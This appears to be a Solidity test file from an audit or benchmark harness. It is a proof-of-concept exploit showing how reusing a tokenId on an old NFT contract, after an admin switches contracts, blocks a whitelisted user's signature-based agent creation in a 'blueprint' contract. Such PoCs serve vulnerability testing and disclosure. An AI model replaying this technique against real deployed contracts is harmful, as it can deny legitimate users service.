// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L09b1_r4 is ExhibitHarness {
    address constant RELAYER = address(0xBEEF);
    uint256 constant CAROL_PK = 0xC401;
    uint256 constant BOB_PK = 0xB0B;

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _data(
        bytes32 pid,
        string memory prop,
        address worker,
        string memory url,
        uint256 tokenId,
        bytes memory sig
    ) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid,
            prop,
            worker,
            url,
            tokenId,
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);

        address alice = address(0xA11CE);
        address carol = vm.addr(CAROL_PK);
        address bob = vm.addr(BOB_PK);
        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        MockERC721 oldNFT = new MockERC721();
        MockERC721 newNFT = new MockERC721();
        oldNFT.mint(alice, 4);
        newNFT.mint(carol, 5);
        newNFT.mint(bob, 4);

        blueprint.setNFTContractAddress(address(newNFT));
        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);

        string memory prop = "proposal";
        string memory url = "server";

        // Probe 1: legitimate whitelisted user (Carol) creates agent with fresh tokenId 5 on new NFT.
        bytes32 pid1 = bytes32(uint256(1));
        bytes memory sigCarol = _sign(CAROL_PK, pid1, prop, url);
        bytes memory dataBefore = _data(pid1, prop, dummyAddress, url, 5, sigCarol);
        vm.prank(RELAYER);
        bool okBefore = _probe("whitelist_sig_tokenid_collision", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker (Alice) burns tokenId 4 on the old NFT contract, poisoning the global tokenId map.
        blueprint.setNFTContractAddress(address(oldNFT));
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), prop, dummyAddress, url, 4);

        // Owner switches back to the new NFT contract; Bob legitimately owns tokenId 4 there.
        blueprint.setNFTContractAddress(address(newNFT));

        // Probe 2: Bob's fresh whitelisted WithSig creation with tokenId 4 must now revert.
        bytes32 pid3 = bytes32(uint256(3));
        bytes memory sigBob = _sign(BOB_PK, pid3, prop, url);
        bytes memory dataAfter = _data(pid3, prop, dummyAddress, url, 4, sigBob);
        vm.prank(RELAYER);
        bool okAfter = _probe("whitelist_sig_tokenid_collision", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe succeeded");
    }
}

